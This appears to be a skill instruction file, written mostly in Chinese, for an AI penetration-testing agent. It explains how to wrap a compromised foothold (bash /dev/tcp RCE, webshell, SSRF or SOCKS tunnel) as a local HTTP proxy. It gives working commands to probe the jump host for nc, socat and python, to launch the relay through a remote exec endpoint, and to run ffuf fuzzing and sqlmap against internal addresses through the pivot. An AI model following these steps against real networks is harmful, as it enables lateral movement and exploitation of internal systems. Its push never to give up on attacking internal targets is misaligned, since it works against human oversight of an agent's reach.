---
name: pivot-http-proxy
description: Expose any restricted jump-host or foothold primitive (RCE via bash /dev/tcp, nc, php, python; SSRF HTTP fetchers; SOCKS5 tunnels; or custom command bridges) as a standard local HTTP(S) proxy (`http://127.0.0.1:<port>`) inside the Suisei sandbox so `ffuf`, `curl`, `sqlmap`, and Python scanners work against internal targets without needing tools on the jump host.
---

# 跳板代理与 HTTP(S) 封装 Skill (`pivot-http-proxy`)

拿到跳板容器、Webshell、RCE 或内网 SSRF 后，**即使目标容器里没有 `curl`、`python3`、`ffuf`、`sqlmap`、`nmap`、`socat`，也绝不要放弃使用这些 Web 工具**。正确做法是在 Suisei 沙箱本地用 `scripts/pivot_proxy.py` 把跳板的转发能力**封装成一个标准 HTTP(S) 代理 `http://127.0.0.1:18080`**，随后把全部本地工具通过 `-x http://127.0.0.1:18080` 直接打进内网。

配套文件（位于本 Skill 目录下）：
- `scripts/pivot_proxy.py`：零第三方依赖的本地多线程 HTTP/HTTPS 代理封装器（支持 `socks5`、`rce-http`、`ssrf`、`cmd` 四种后端及 `--tls-mitm`、`--rps` 限速）。
- `references/relay-backends.md`：4 类受限环境（`bash` `/dev/tcp`、精简 `nc`/`php`/`python`、SSRF、自定义协议/DB RCE 桥接）的完整命令模板与排错指南。
- `references/custom-templates.md`：当目标有定制鉴权、Cookie/CSRF 会话、加密/签名参数或特殊解包逻辑时，可直接复制到 `./artifacts/` 并只改 `forward_request` / `forward` 函数的两个可修改模板（`--mode cmd` 插件模板 + 独立单文件代理模板）。

---

## 一、四步标准工作流

### 1. 一次探明跳板转发能力

在跳板上用一条轻量命令确认可用原语（不要逐个工具拆轮次试探）：

```sh
for c in bash nc ncat socat python3 php node ssh; do command -v $c 2>/dev/null; done
```

按稳定性从高到低选型：
1. **持久双向通道**（`ssh -D` / `chisel` / `python3` / `socat`）→ 优先建 SOCKS5/端口隧道，再用 `--mode socks5` 统一封装出 HTTP(S) 代理（支持完整 `CONNECT` 隧道与高并发）。
2. **仅命令执行 RCE / Webshell**（甚至只有 `bash` `/dev/tcp` + `base64`）→ 用 `--mode rce-http`（支持 `--target-engine bash|nc|php|python`）。
3. **仅内网 SSRF / Preview 拉取接口** → 用 `--mode ssrf`（支持 GET/POST/JSON 模板、响应体 JSON/正则解包，以及 `--tls-mitm`）。
4. **特殊通道**（PHP `eval`、SQLi/DB RCE、自定义 RPC）→ 用 `--mode cmd --bridge-cmd '...'` 对接 10 行胶水脚本。

### 2. 用 `background_process` 拉起稳定本地 HTTP(S) 代理

```bash
SKILL_DIR="$(find /opt/suisei-skills ./skills -maxdepth 2 -name pivot-http-proxy -type d 2>/dev/null | head -n 1)"

# 示例 A：跳板只有 bash (/dev/tcp) 的 HTTP RCE，直接封装出本地 HTTP(S) 代理
python3 "$SKILL_DIR/scripts/pivot_proxy.py" \
  --mode rce-http \
  --rce-url 'http://JUMP_HOST/exec' --rce-method POST --rce-param cmd \
  --target-engine bash --rps 3 --tls-mitm --listen 127.0.0.1:18080

# 示例 B：封装已有的 SSH/Chisel SOCKS5 隧道（127.0.0.1:1080 -> HTTP/HTTPS 代理）
python3 "$SKILL_DIR/scripts/pivot_proxy.py" \
  --mode socks5 --upstream 127.0.0.1:1080 --listen 127.0.0.1:18080
```

> 长驻代理进程请通过 `background_process` 启动（禁止用裸 `nohup ... &` 在 `bash` 结束后被沙箱回收），并记录日志以便排错。详细 `ssrf` / `cmd` 参数按需 `read`：`references/relay-backends.md`。

### 3. 自检并驱动本地 Web Tool 扫描内网

先清掉可能污染私网的外部代理环境变量，再显式指定 `-x http://127.0.0.1:18080` 验证 1 次基线请求：

```bash
# 1) 单发校验代理连通性
env -u http_proxy -u https_proxy -u HTTP_PROXY -u HTTPS_PROXY -u all_proxy -u ALL_PROXY \
  curl -sS -i --max-time 12 -x http://127.0.0.1:18080 'http://172.20.0.5:8080/'

# 2) 用 ffuf 扫内网隐藏路由（经跳板并发压在 -t 2~4，防止打挂跳板/触发限流）
env -u http_proxy -u https_proxy -u HTTP_PROXY -u HTTPS_PROXY -u all_proxy -u ALL_PROXY \
  ffuf -noninteractive -t 2 -timeout 12 -maxtime 90 -ac \
  -x http://127.0.0.1:18080 \
  -w /usr/share/wordlists/onelistforallmicro.txt \
  -u 'http://172.20.0.5:8080/FUZZ' -of json -o ./artifacts/internal_ffuf.json

# 3) 用 sqlmap / Python requests 复现内网漏洞
sqlmap -u 'http://172.20.0.5:8080/api/item?id=1' --proxy='http://127.0.0.1:18080' --batch --threads=2 --timeout=12
```

### 4. 按需定制代理脚本（非标接口/特殊会话）

若跳板需要登录 Cookie、动态 CSRF、签名加密或自定义协议解包，**不要从零重写 HTTP 代理服务器**：先 `read` `references/custom-templates.md`，按需二选一复制到 `./artifacts/` 后只改 `TODO` 转发函数：
- **模板 A（`./artifacts/bridge.py`）**：只写 ~30 行 `forward_request(req)`，挂在 `pivot_proxy.py --mode cmd --bridge-cmd 'python3 ./artifacts/bridge.py'` 下，直接继承 `CONNECT --tls-mitm` 与 `--rps` 限速。
- **模板 B（`./artifacts/standalone_proxy.py`）**：独立单文件代理，内置持久化 `requests.Session`（`trust_env = False`），适合需要跨请求维持登录态或重写请求/响应的场景。

### 5. 关键工程边界

- **低并发 + 限速**：经单跳 RCE/SSRF 转发时，工具并发严格控制在 `<= 2~4` 并设置 `--rps 2~5`，防止把跳板 Web 进程打挂。
- **HTTPS 内网服务**：`--mode socks5` 原生透明支持 `CONNECT`；`rce-http` / `ssrf` / `cmd` 如需访问内网 `https://` 且工具会发 `CONNECT`，启动代理时加上 `--tls-mitm`（配合 `curl -k -x`；`ffuf` 默认不校验证书）。
- **切勿混用外网系统代理**：运行 `ffuf`/`curl` 前先 `env -u` 清掉环境代理，只用显式 `-x http://127.0.0.1:18080` 发往内网目标。

---

## 二、结果沉淀（`record_fact`）

- 代理链路打通后立即写入 `path: "pivot/http-proxy"`（写明监听地址 `127.0.0.1:<port>`、底层转发模式、验证连通的内网目标与安全并发上限），方便后续轮次或 `web-path-discovery` / `token-usage-fuzz` Subagent 直接复用。
- 若某转发模式在目标上因缺少原语或出网策略失败，记录精确条件到 `path: "negative/pivot/<mode>"`，并切换备选后端，不要反复重试同一失败原语。
